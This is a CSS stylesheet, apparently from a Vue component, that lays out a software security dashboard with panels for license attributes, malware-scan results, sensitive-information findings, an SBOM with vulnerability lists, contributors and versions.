.ld-drawer-title { min-width: 0; }
.ld-name {
  margin: 0 0 8px;
  font-size: 15px;
  font-weight: 700;
  color: #111827;
  line-height: 1.4;
  word-break: break-word;
}
.ld-sub {
  display: flex;
  align-items: center;
  gap: 8px;
}
.ld-drawer-close {
  flex-shrink: 0;
  width: 28px;
  height: 28px;
  border: none;
  background: #f3f4f6;
  color: #6b7280;
  font-size: 16px;
  line-height: 1;
  border-radius: 6px;
  cursor: pointer;
  transition: background 0.15s, color 0.15s;
}
.ld-drawer-close:hover { background: #fee2e2; color: #3861ce; }
.ld-drawer-body {
  flex: 1;
  overflow-y: auto;
  padding: 16px 20px 28px;
}
.ld-dl { margin: 0; }
.ld-dl-row {
  display: grid;
  grid-template-columns: 92px 1fr;
  gap: 10px;
  padding: 7px 0;
  border-bottom: 1px solid #f3f4f6;
  font-size: 13px;
  align-items: baseline;
}
.ld-dl-row:last-child { border-bottom: none; }
.ld-dl-row dt { color: #9ca3af; font-weight: 500; word-break: keep-all; }
.ld-dl-row dd { margin: 0; color: #374151; word-break: break-word; min-width: 0; }

/* 属性分组 */
.ld-section { margin-top: 18px; }
.ld-section-title {
  margin: 0 0 10px;
  font-size: 13px;
  font-weight: 700;
  color: #111827;
  display: flex;
  align-items: center;
  gap: 6px;
}
.ld-section-ico {
  display: inline-flex;
  align-items: center;
  justify-content: center;
  width: 18px;
  height: 18px;
  border-radius: 50%;
  font-size: 11px;
  font-weight: 800;
  color: #fff;
  flex-shrink: 0;
}
.ld-section-title--perm .ld-section-ico { background: #16a34a; }
.ld-section-title--lim .ld-section-ico { background: #dc2626; }
.ld-section-title--cond .ld-section-ico { background: #2563eb; }
.ld-tags {
  display: flex;
  flex-wrap: wrap;
  gap: 8px;
}
.ld-tag {
  display: inline-block;
  padding: 4px 12px;
  font-size: 12px;
  font-weight: 600;
  border-radius: 999px;
  border: 1px solid #e5e7eb;
}
.ld-tag--perm { background: #f0fdf4; color: #16a34a; border-color: #bbf7d0; }
.ld-tag--lim { background: #fef2f2; color: #dc2626; border-color: #fecaca; }
.ld-tag--cond { background: #eff6ff; color: #2563eb; border-color: #bfdbfe; }

/* 描述 */
.ld-desc {
  margin: 0;
  font-size: 13px;
  color: #6b7280;
  line-height: 1.7;
  word-break: break-word;
  background: #f9fafb;
  border: 1px solid #eceef2;
  border-radius: 6px;
  padding: 12px 14px;
}

/* ===== 单许可证属性三卡 ===== */
.lic-attr-card {
  display: flex;
  flex-direction: column;
}
.lic-attr-card .ld-tags { margin-top: 2px; }
.lic-attr-ico {
  display: inline-flex;
  align-items: center;
  justify-content: center;
  width: 20px;
  height: 20px;
  border-radius: 50%;
  font-size: 11px;
  font-weight: 800;
  color: #fff;
}
.lic-attr-ico--perm { background: #16a34a; }
.lic-attr-ico--lim { background: #dc2626; }
.lic-attr-ico--cond { background: #2563eb; }

/* ============================================================
   MALWARE — 恶意代码检测
   ============================================================ */
.mal-progress { display: flex; align-items: center; gap: 10px; margin-top: 14px; }
.mal-progress-track {
  flex: 1;
  height: 6px;
  border-radius: 3px;
  background: #f3f4f6;
  overflow: hidden;
}
.mal-progress-fill {
  height: 100%;
  border-radius: 3px;
  background: linear-gradient(90deg, #16a34a, #4ade80);
  transition: width 0.5s ease;
}
.mal-progress-text {
  font-size: 11px;
  font-weight: 600;
  color: #6b7280;
  white-space: nowrap;
}
.mal-engine-list {
  display: flex;
  flex-direction: column;
  gap: 8px;
}
.mal-engine-row {
  display: flex;
  align-items: center;
  justify-content: space-between;
  gap: 10px;
  padding: 8px 12px;
  background: #f9fafb;
  border: 1px solid #eceef2;
  border-radius: 6px;
  font-size: 13px;
}
.mal-engine-name { color: #374151; font-weight: 500; }
.mal-engine-status {
  flex-shrink: 0;
  padding: 2px 8px;
  border-radius: 4px;
  font-size: 11px;
  font-weight: 600;
}
.mal-st--ok { background: #dcfce7; color: #16a34a; }
.mal-st--warn { background: #fef3c7; color: #d97706; }
.mal-list-item {
  display: flex;
  flex-wrap: wrap;
  align-items: center;
  gap: 8px;
  padding: 9px 0;
  border-bottom: 1px solid #f3f4f6;
  font-size: 13px;
}
.mal-list-item:last-child { border-bottom: none; }
.mal-level {
  display: inline-block;
  padding: 2px 8px;
  border-radius: 4px;
  font-size: 11px;
  font-weight: 600;
  flex-shrink: 0;
}
.mal-level--malicious { background: #fef2f2; color: #991b1b; }
.mal-level--suspicious { background: #fef3c7; color: #d97706; }
.mal-file {
  font-family: 'SF Mono', 'Cascadia Code', Consolas, monospace;
  font-size: 12px;
  color: #374151;
  min-width: 160px;
  flex-shrink: 0;
}
.mal-type {
  flex-shrink: 0;
  font-size: 11px;
  font-weight: 600;
  color: #374151;
  background: #f3f4f6;
  padding: 2px 8px;
  border-radius: 4px;
}
.mal-desc { flex: 1; color: #6b7280; min-width: 0; }
.mal-empty {
  padding: 24px 0;
  text-align: center;
  font-size: 13px;
  color: #16a34a;
  font-weight: 500;
}

/* 安全检测：恶意代码与敏感信息共用一组子页签、筛选表格和详情抽屉 */
.security-subtabs {
  display: flex;
  flex-wrap: wrap;
  gap: 8px;
  margin: 0 0 16px;
  padding: 0;
  border: 0;
  background: none;
}
.security-subtabs button {
  padding: 6px 16px;
  border: 1px solid #dfe3ea;
  border-radius: 50px;
  background: #fff;
  color: #6b7280;
  font: inherit;
  font-size: 13px;
  cursor: pointer;
  transition: border-color 0.15s, color 0.15s;
}
.security-subtabs button:hover { border-color: #a9c6ec; color: #005BCB; }
.security-subtabs button.is-active {
  border-color: #005BCB;
  color: #005BCB;
}
.security-subpanel { min-width: 0; }
.security-list-card { min-width: 0; padding-bottom: 10px; }
/* 恶意代码扫描：标题与文件搜索框同一行 */
.security-card-header {
  display: flex;
  align-items: center;
  justify-content: space-between;
  gap: 12px;
}
.security-file-search {
  width: 260px;
  height: 28px;
  /* 左侧留出图标位置 */
  padding: 0 11px 0 30px;
  border: 1px solid #e3e8ef;
  border-radius: 6px;
  background-color: #f6f8fa;
  background-image: url("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='14' height='14' viewBox='0 0 24 24' fill='none' stroke='%2398a2b3' stroke-width='2' stroke-linecap='round'%3E%3Ccircle cx='11' cy='11' r='7'/%3E%3Cpath d='M20 20l-3.6-3.6'/%3E%3C/svg%3E");
  background-repeat: no-repeat;
  background-position: 10px center;
  background-size: 13px 13px;
  font-size: 12.5px;
  color: #1f2937;
}
.security-file-search::placeholder { color: #98a2b3; }
.security-file-search:focus { outline: none; border-color: #c7d2e0; background-color: #f0f3f7; }
.security-filter-row {
  display: grid;
  grid-template-columns: repeat(5, minmax(120px, 1fr)) minmax(220px, 1.3fr) auto;
  gap: 10px;
  margin: 12px 0 16px;
}
/* 三个子页签筛选行统一：控件高度比默认矮 6px */
.security-filter-row--malware,
.security-filter-row--sensitive {
  grid-template-columns: repeat(4, minmax(120px, 1fr)) auto;
}
.security-filter-row--bad {
  grid-template-columns: repeat(3, minmax(120px, 1fr)) auto;
}
.security-filter-row--malware select,
.security-filter-row--malware .security-reset,
.security-filter-row--sensitive select,
.security-filter-row--sensitive .security-reset,
.security-filter-row--bad select,
.security-filter-row--bad .security-reset {
  height: 32px;
}
.security-filter-row select,
.security-filter-row input,
.security-reset,
.security-pager select {
  min-width: 0;
  height: 32px;
  padding: 0 11px;
  border: 1px solid #d8dde6;
  border-radius: 5px;
  background: #fff;
  color: #374151;
  font: inherit;
  font-size: 12px;
}
.security-filter-row input { grid-column: 6; }
.security-reset { cursor: pointer; white-space: nowrap; }
.security-reset:hover { background: #f9fafb; }
.security-table-wrap { width: 100%; overflow-x: auto; }
.security-table { width: 100%; min-width: 820px; border-collapse: collapse; table-layout: fixed; }
.security-table:not(.security-table--bad) th:nth-child(1) { width: 15%; }
.security-table:not(.security-table--bad) th:nth-child(2) { width: 12%; }
.security-table:not(.security-table--bad) th:nth-child(3) { width: 13%; }
.security-table:not(.security-table--bad) th:nth-child(4) { width: 16%; }
.security-table:not(.security-table--bad) th:nth-child(5) { width: 9%; }
.security-table:not(.security-table--bad) th:nth-child(6) { width: 8%; }
.security-table:not(.security-table--bad) th:nth-child(7) { width: 27%; }
.security-table--bad { min-width: 880px; }
.security-table--bad th:nth-child(1) { width: 22%; }
.security-table--bad th:nth-child(2) { width: 14%; }
.security-table--bad th:nth-child(3) { width: 20%; }
.security-table--bad th:nth-child(4) { width: 12%; }
.security-table--bad th:nth-child(5) { width: 32%; }
.security-table th {
  padding: 12px 10px;
  background: #f3f4f6;
  color: #858b95;
  font-size: 12px;
  font-weight: 600;
  text-align: left;
  white-space: nowrap;
}
.security-table th:first-child { border-radius: 6px 0 0 0; }
.security-table th:last-child { border-radius: 0 8px 0 0; }
.security-table td {
  padding: 12px 10px;
  border-bottom: 1px solid #e9edf3;
  color: #30343b;
  font-size: 12px;
  line-height: 1.5;
  overflow-wrap: anywhere;
}
/* 最后一行不画下边框，避免表格底部多出一条线叠着空白 */
.security-table tbody tr:last-child td { border-bottom: 0; }
.security-table tbody tr:not(:has(.security-empty)) { cursor: pointer; }
.security-table tbody tr:hover { background: #f8faff; }
.security-file-link { padding: 0; border: 0; background: none; color: #1670d2; font: inherit; text-align: left; cursor: pointer; }
.security-severity, .security-confidence { display: inline-block; font-weight: 600; white-space: nowrap; }
.security-severity.is-critical, .security-confidence.is-critical { color: #be123c; }
.security-severity.is-high, .security-confidence.is-high { color: #e11d48; }
.security-severity.is-medium, .security-confidence.is-medium { color: #f97316; }
.security-severity.is-low, .security-confidence.is-low { color: #8b929d; }
.security-empty { padding: 32px !important; text-align: center; color: #9ca3af !important; }
.security-pager { display: flex; align-items: center; justify-content: space-between; gap: 12px; padding: 8px 2px 0; color: #8b929d; font-size: 12px; }
.security-pager > div { display: flex; align-items: center; gap: 10px; color: #374151; }
.security-pager button { width: 30px; height: 30px; border: 1px solid #e5e7eb; border-radius: 6px; background: #fff; cursor: pointer; }
.security-pager button:disabled { color: #c4c8d0; cursor: not-allowed; }
.security-detail-overlay { position: fixed; inset: 0; z-index: 1200; display: flex; justify-content: flex-end; background: rgba(17,24,39,.45); }
.security-detail-drawer { display: flex; flex-direction: column; width: min(620px, 54vw); height: 100%; background: #fff; box-shadow: -8px 0 28px rgba(15,23,42,.12); }
.security-detail-header { display: flex; align-items: center; justify-content: space-between; min-height: 54px; padding: 0 22px; border-bottom: 1px solid #e5e7eb; }
.security-detail-header h3 { margin: 0; color: #111827; font-size: 16px; }
.security-detail-header button { width: 30px; height: 30px; border: 0; border-radius: 6px; background: transparent; color: #6b7280; font-size: 22px; cursor: pointer; }
.security-detail-header button:hover { background: #f3f4f6; }
.security-detail-body { flex: 1; overflow-y: auto; padding: 18px 22px 28px; }
.security-detail-section { margin-bottom: 22px; }
.security-detail-section h4 { margin: 0 0 12px; color: #111827; font-size: 13px; font-weight: 700; }
.security-detail-meta { margin: 0; }
.security-detail-meta > div { display: grid; grid-template-columns: 82px minmax(0, 1fr); gap: 12px; padding: 7px 0; border-bottom: 1px solid #f1f2f4; font-size: 12px; }
.security-detail-meta dt { color: #9ca3af; }
.security-detail-meta dd { min-width: 0; margin: 0; color: #374151; overflow-wrap: anywhere; }
/* 恶意代码详情：只留两行基础信息，行间不加分割线 */
.security-detail-meta--plain > div { padding: 4px 0; border-bottom: 0; }
.security-detail-meta--plain dd { display: flex; align-items: flex-start; gap: 6px; }
.security-detail-text { min-width: 0; overflow-wrap: anywhere; }
/* 复制按钮：纯图标，无边框底色 */
.security-copy-btn {
  display: inline-flex;
  align-items: center;
  justify-content: center;
  flex-shrink: 0;
  width: 22px;
  height: 22px;
  padding: 0;
  border: 0;
  background: none;
  color: #9ca3af;
  cursor: pointer;
}
.security-copy-btn:hover { color: #255ac4; }
/* 威胁内容表格：灰色表头 */
.security-detail-table {
  width: 100%;
  overflow: hidden;
  border: 1px solid #e5e7eb;
  border-radius: 5px;
  border-collapse: separate;
  border-spacing: 0;
  font-size: 12px;
}
.security-detail-table th { padding: 8px 12px; background: #f4f4f4; color: #374151; font-weight: 600; text-align: left; }
.security-detail-table td { padding: 10px 12px; color: #374151; line-height: 1.6; }
/* 敏感信息：检测结果行区域自身滚动（滚动条只出现在行区域） */
.sd-trace-scroll { max-height: 240px; overflow-y: auto; border: 1px solid #e5e7eb; border-top: 0; border-radius: 0 0 4px 4px; }
/* 敏感信息：检测结果表格（行可点选） */
.sd-trace-table { width: 100%; border-collapse: collapse; table-layout: fixed; font-size: 12px; }
/* 表头与行区域拼成一个 4px 圆角外框 */
.sd-trace-table--head { border: 1px solid #e5e7eb; border-bottom: 0; border-radius: 4px 4px 0 0; }
.sd-col-file { width: 40%; }
.sd-col-line { width: 12%; }
.sd-col-desc { width: 48%; }
.sd-trace-table th { padding: 8px 10px; background: #f4f4f4; color: #374151; font-weight: 600; text-align: left; }
.sd-trace-table tbody td { padding: 7px 10px; border-top: 1px solid #eef1f5; color: #374151; }
.sd-trace-table tbody tr { cursor: pointer; }
.sd-trace-table tbody tr:hover { background: #f8fafc; }
.sd-trace-table tbody tr.is-active { background: #eef4ff; }
.sd-trace-table tbody tr.is-active td { color: #255ac4; }
/* 敏感信息：当前文件名（当次只展示一个文件，主题蓝） */
.sd-file-name {
  padding: 6px 12px;
  overflow: hidden;
  border: 1px solid #cfe0f7;
  border-bottom: 0;
  border-radius: 5px 5px 0 0;
  background: #f2f7fd;
  color: #005BCB;
  font-size: 12px;
  font-weight: 600;
  text-overflow: ellipsis;
  white-space: nowrap;
}
/* Java 高亮配色：v-html 生成的 span 无 scoped 标记，需 deep 穿透 */
.sd-code-line :deep(.sd-tk-kw) { color: #005BCB; font-weight: 600; }
.sd-code-line :deep(.sd-tk-str) { color: #0f7a4f; }
.sd-code-line :deep(.sd-tk-com) { color: #9aa4b2; font-style: italic; }
.sd-code-line :deep(.sd-tk-num) { color: #b45309; }
.sd-code-line :deep(.sd-tk-anno) { color: #7c3aed; }
/* 敏感信息：代码文件渲染框（固定高度、命中行高亮） */
.sd-code-box { height: 260px; overflow: auto; padding: 8px 0; border: 1px solid #e5e7eb; border-radius: 0 0 5px 5px; background: #fff; }
.sd-code-line { display: grid; grid-template-columns: 46px minmax(0, 1fr); padding: 0 10px; font: 11.5px/1.7 ui-monospace, SFMono-Regular, Menlo, monospace; color: #374151; }
.sd-code-line.is-hit { background: #fdf3d3; }
.sd-code-num { color: #9ca3af; text-align: right; padding-right: 10px; user-select: none; }
.sd-code-line code { white-space: pre-wrap; overflow-wrap: anywhere; }
.security-detail-result, .security-detail-content { padding: 13px 14px; border: 1px solid #e5e7eb; border-radius: 5px; color: #374151; font-size: 12px; line-height: 1.6; }
.security-detail-result { background: #f8fafc; font-weight: 600; }
/* 不良信息处置建议：三类结论统一展示 */
.security-detail-advice {
  padding: 12px 14px;
  border: 1px solid #e5e7eb;
  border-radius: 5px;
  background: #f8fafc;
  color: #374151;
  font-size: 12px;
  line-height: 1.6;
}
.security-detail-log { margin-bottom: 10px; padding: 12px 14px; border-radius: 6px; background: #f4f6f8; color: #4b5563; }
.security-detail-log strong { font-size: 12px; }
.security-detail-log pre { margin: 10px 0 0; white-space: pre-wrap; overflow-wrap: anywhere; font: 11px/1.65 ui-monospace, SFMono-Regular, Menlo, monospace; }
.security-detail-empty { margin: 0; color: #9ca3af; font-size: 12px; }
.bad-info-code { overflow-x: auto; padding: 10px 0; border: 1px solid #e5e7eb; border-radius: 5px; background: #f8fafc; color: #374151; font: 12px/1.7 ui-monospace, SFMono-Regular, Menlo, monospace; }
.bad-info-code-line { display: grid; grid-template-columns: 46px minmax(0,1fr); min-width: max-content; padding: 0 12px; }
.bad-info-line-number { padding-right: 12px; color: #9ca3af; text-align: right; user-select: none; }
.bad-info-code-line code { white-space: pre; }
.bad-info-code-line mark { border-radius: 2px; background: #fee2e2; color: #b91c1c; }
@media (max-width: 980px) {
  .security-filter-row { grid-template-columns: repeat(2, minmax(140px, 1fr)); }
  .security-filter-row input { grid-column: auto; }
  .security-filter-row .security-reset { justify-self: start; }
  .security-detail-drawer { width: min(620px, 88vw); }
}
@media (max-width: 560px) {
  .security-filter-row { grid-template-columns: 1fr; }
  .security-pager { align-items: flex-start; flex-direction: column; }
  .security-pager > div { flex-wrap: wrap; }
}

/* ============================================================
   SBOM — 软件物料清单
   ============================================================ */
/* 概览卡与风险分析卡并排：内部内容撑满卡片，保证两卡等高 */
.sbom-overview,
.sbom-risk-grid {
  flex: 1;
}
/* 概览：组件总数 hero + 依赖构成比例条 */
.sbom-overview {
  display: grid;
  grid-template-columns: minmax(0, 1fr) minmax(0, 1.4fr);
  gap: 20px;
  align-items: center;
}
.sbom-hero {
  display: flex;
  flex-direction: column;
  align-items: center;
  gap: 4px;
  padding: 14px 10px;
  background: linear-gradient(145deg, #f8f9fb, #f3f4f6);
  border: 1px solid #eceef2;
  border-radius: 8px;
}
.sbom-hero-num {
  font-size: 34px;
  font-weight: 800;
  color: #111827;
  font-variant-numeric: tabular-nums;
  line-height: 1.1;
}
.sbom-hero-lbl {
  font-size: 12px;
  color: #6b7280;
}
.sbom-hero-lic {
  margin-top: 2px;
  font-size: 11px;
  font-weight: 600;
  color: #3861ce;
  background: rgba(56, 97, 206, 0.08);
  padding: 2px 10px;
  border-radius: 999px;
}
.sbom-deps {
  display: flex;
  flex-direction: column;
  gap: 8px;
  min-width: 0;
}
.sbom-dep-row {
  display: flex;
  align-items: center;
  gap: 8px;
  font-size: 12.5px;
}
.sbom-dep-dot {
  width: 9px;
  height: 9px;
  border-radius: 50%;
  flex-shrink: 0;
}
.sbom-dep-dot--direct { background: #2563eb; }
.sbom-dep-dot--trans { background: #9ca3af; }
.sbom-dep-name { color: #6b7280; }
.sbom-dep-num {
  margin-left: auto;
  font-weight: 700;
  color: #111827;
  font-variant-numeric: tabular-nums;
}
.sbom-dep-pct {
  width: 44px;
  text-align: right;
  font-size: 11px;
  font-weight: 600;
  color: #9ca3af;
  font-variant-numeric: tabular-nums;
}
.sbom-dep-bar {
  height: 6px;
  border-radius: 999px;
  background: #e5e7eb;
  overflow: hidden;
  margin-top: 2px;
}
.sbom-dep-fill {
  height: 100%;
  background: linear-gradient(90deg, #2563eb, #60a5fa);
  border-radius: 999px;
  transition: width 0.5s ease;
}
@media (max-width: 720px) {
  .sbom-overview { grid-template-columns: 1fr; gap: 12px; }
}

/* 风险分析：彩色图标 + 数值 */
/* 与概览并排时为半宽卡片，三个指标一排展示 */
.sbom-risk-grid {
  display: grid;
  grid-template-columns: repeat(3, 1fr);
  gap: 10px;
  align-items: stretch;
}
.sbom-risk-item {
  display: flex;
  align-items: center;
  gap: 10px;
  padding: 12px;
  background: #f9fafb;
  border: 1px solid #eceef2;
  border-radius: 8px;
  min-height: 58px;
}
.sbom-risk-ico {
  display: inline-flex;
  align-items: center;
  justify-content: center;
  width: 34px;
  height: 34px;
  border-radius: 6px;
  font-size: 15px;
  color: #fff;
  flex-shrink: 0;
}
.sbom-risk-ico--crit { background: #dc2626; }
.sbom-risk-ico--high { background: #d97706; }
.sbom-risk-ico--ok { background: #16a34a; }
.sbom-risk-ico--warn { background: #2563eb; }
.sbom-risk-ico--accent { background: #0d9488; }
/* 有漏洞时：漏洞总数卡片红色警示态 */
.sbom-risk-item--danger {
  background: linear-gradient(145deg, #fef2f2, #fdf6f6);
  border-color: rgba(220, 38, 38, 0.25);
}
.sbom-risk-main {
  display: flex;
  flex-direction: column;
  min-width: 0;
}
.sbom-risk-num {
  font-size: 20px;
  font-weight: 800;
  color: #111827;
  font-variant-numeric: tabular-nums;
  line-height: 1.15;
}
.sbom-risk-lbl {
  font-size: 11px;
  color: #6b7280;
  margin-top: 1px;
}
.sbom-risk-hint {
  margin-left: auto;
  max-width: 40%;
  font-size: 10.5px;
  color: #9ca3af;
  text-align: right;
  line-height: 1.4;
  flex-shrink: 0;
}
@media (max-width: 720px) {
  .sbom-risk-grid { grid-template-columns: 1fr; }
  .sbom-risk-hint { max-width: 55%; }
}

/* 风险分析：漏洞组件清单 */
.sbom-vuln-list {
  margin-top: 12px;
  border-top: 1px solid #f3f4f6;
}
.sbom-vuln-row {
  display: flex;
  flex-wrap: wrap;
  align-items: center;
  gap: 8px;
  padding: 9px 0;
  border-bottom: 1px solid #f3f4f6;
  font-size: 13px;
}
.sbom-vuln-row:last-child { border-bottom: none; }
.sbom-vuln-cve {
  font-family: 'SF Mono', 'Cascadia Code', Consolas, monospace;
  font-size: 12px;
  color: #374151;
  min-width: 130px;
  flex-shrink: 0;
}
.sbom-vuln-component {
  flex: 1;
  min-width: 0;
  color: #374151;
  font-weight: 500;
}
.sbom-vuln-cvss {
  flex-shrink: 0;
  font-size: 11px;
  font-weight: 600;
  font-variant-numeric: tabular-nums;
  color: #374151;
  background: #f3f4f6;
  border-radius: 999px;
  padding: 1px 8px;
  white-space: nowrap;
}
@media (max-width: 768px) {
  .sbom-vuln-cve { min-width: 0; width: auto; }
}

.sbom-list-item {
  display: flex;
  flex-wrap: wrap;
  align-items: center;
  gap: 8px;
  padding: 9px 0;
  border-bottom: 1px solid #f3f4f6;
  font-size: 13px;
}
.sbom-list-item:last-child { border-bottom: none; }
.sbom-group {
  font-family: 'SF Mono', 'Cascadia Code', Consolas, monospace;
  font-size: 11px;
  color: #9ca3af;
  width: 220px;
  overflow: hidden;
  text-overflow: ellipsis;
  white-space: nowrap;
  flex-shrink: 0;
}
.sbom-artifact { flex: 1; min-width: 0; color: #374151; font-weight: 500; }
.sbom-ver {
  font-family: 'SF Mono', 'Cascadia Code', Consolas, monospace;
  font-size: 12px;
  color: #6b7280;
  flex-shrink: 0;
}
.sbom-license {
  flex-shrink: 0;
  font-size: 11px;
  font-weight: 600;
  color: #3861ce;
  background: rgba(56, 97, 206, 0.08);
  padding: 2px 8px;
  border-radius: 4px;
}
@media (max-width: 768px) {
  .sbom-group { width: 100%; }
}

/* ============================================================
   CONTRIBUTOR LIST — 修复条宽度和文字对齐
   ============================================================ */
.contrib-row {
  display: flex;
  align-items: center;
  gap: 10px;
  padding: 9px 0;
  border-bottom: 1px solid #f3f4f6;
  font-size: 13px;
}
.contrib-row:last-child { border-bottom: none; }
.contrib-rank {
  width: 22px;
  font-size: 12px;
  font-weight: 600;
  color: #9ca3af;
  text-align: center;
  flex-shrink: 0;
}
.contrib-rank.is-top { color: #3861ce; }
.contrib-avatar {
  width: 28px;
  height: 28px;
  border-radius: 50%;
  background: linear-gradient(135deg, #3861ce, #e06b7e);
  color: #fff;
  display: flex;
  align-items: center;
  justify-content: center;
  font-size: 12px;
  font-weight: 600;
  flex-shrink: 0;
}
.contrib-name {
  min-width: 70px;
  font-weight: 600;
  color: #111827;
  flex-shrink: 0;
}
.contrib-bar {
  flex: 1;
  height: 6px;
  border-radius: 3px;
  background: #f3f4f6;
  overflow: hidden;
  min-width: 40px;
}
.contrib-bar-fill {
  height: 100%;
  border-radius: 3px;
  background: linear-gradient(90deg, #3861ce, #f87171);
  transition: width 0.5s ease;
}
.contrib-commits {
  font-size: 11px;
  color: #6b7280;
  white-space: nowrap;
  width: auto;
  min-width: 64px;
  text-align: right;
  flex-shrink: 0;
}

/* ============================================================
   VERSION LIST — 修复窄屏换行错位
   ============================================================ */
.version-item {
  display: flex;
  flex-wrap: wrap;
  align-items: center;
  gap: 8px 12px;
  padding: 11px 14px;
  margin-bottom: 6px;
  background: #fafafa;
  border: 1px solid #eceef2;
  border-radius: 6px;
  cursor: pointer;
  transition: all .15s;
}
.version-item:hover {
  background: #fff;
  border-color: #e5e7eb;
  box-shadow: 0 1px 4px rgba(0,0,0,0.04);
}
.version-left { display: flex; align-items: center; gap: 6px; flex-shrink: 0; }
.version-pill {
  display: inline-block;
  padding: 2px 8px;
  font-size: 10px;
  font-weight: 700;
  color: #3861ce;
  background: rgba(56,97,206,0.1);
  border-radius: 4px;
}
.version-num {
  font-size: 14px;
  font-weight: 700;
  color: #111827;
  font-variant-numeric: tabular-nums;
}
.version-mid {
  display: flex;
  flex: 1;
  gap: 16px;
  min-width: 0;
  flex-wrap: wrap;
}
.version-date { font-size: 12px; color: #9ca3af; }
.version-vuln { font-size: 12px; color: #6b7280; }
.version-right { flex-shrink: 0; }
.version-score { font-size: 12px; font-weight: 600; color: #374151; }

/* ============================================================
   RESPONSIVE
   ============================================================ */
@media (max-width: 768px) {
  .stat-grid-4 { grid-template-columns: 1fr 1fr; }
  /* 漏洞列表在窄屏让 CVE ID 和描述各占一行 */
  .vuln-list-item { gap: 4px 8px; }
  .vuln-id { min-width: 0; width: auto; }
}
@media (max-width: 560px) {
  .hero-meta-strip {
    flex-direction: column;
    padding: 8px 0;
    gap: 8px;
  }
  .hero-meta-divider {
    width: 100%;
    height: 1px;
    min-height: 0;
    background: #e5e7eb;
  }
  .hero-meta-cell { padding: 0; }
  .stat-grid-3 { grid-template-columns: 1fr 1fr; }
  /* 贡献者列表：窄屏让名字和条换行 */
  .contrib-row { flex-wrap: wrap; gap: 6px; }
  .contrib-name { min-width: 0; width: auto; }
}
</style>
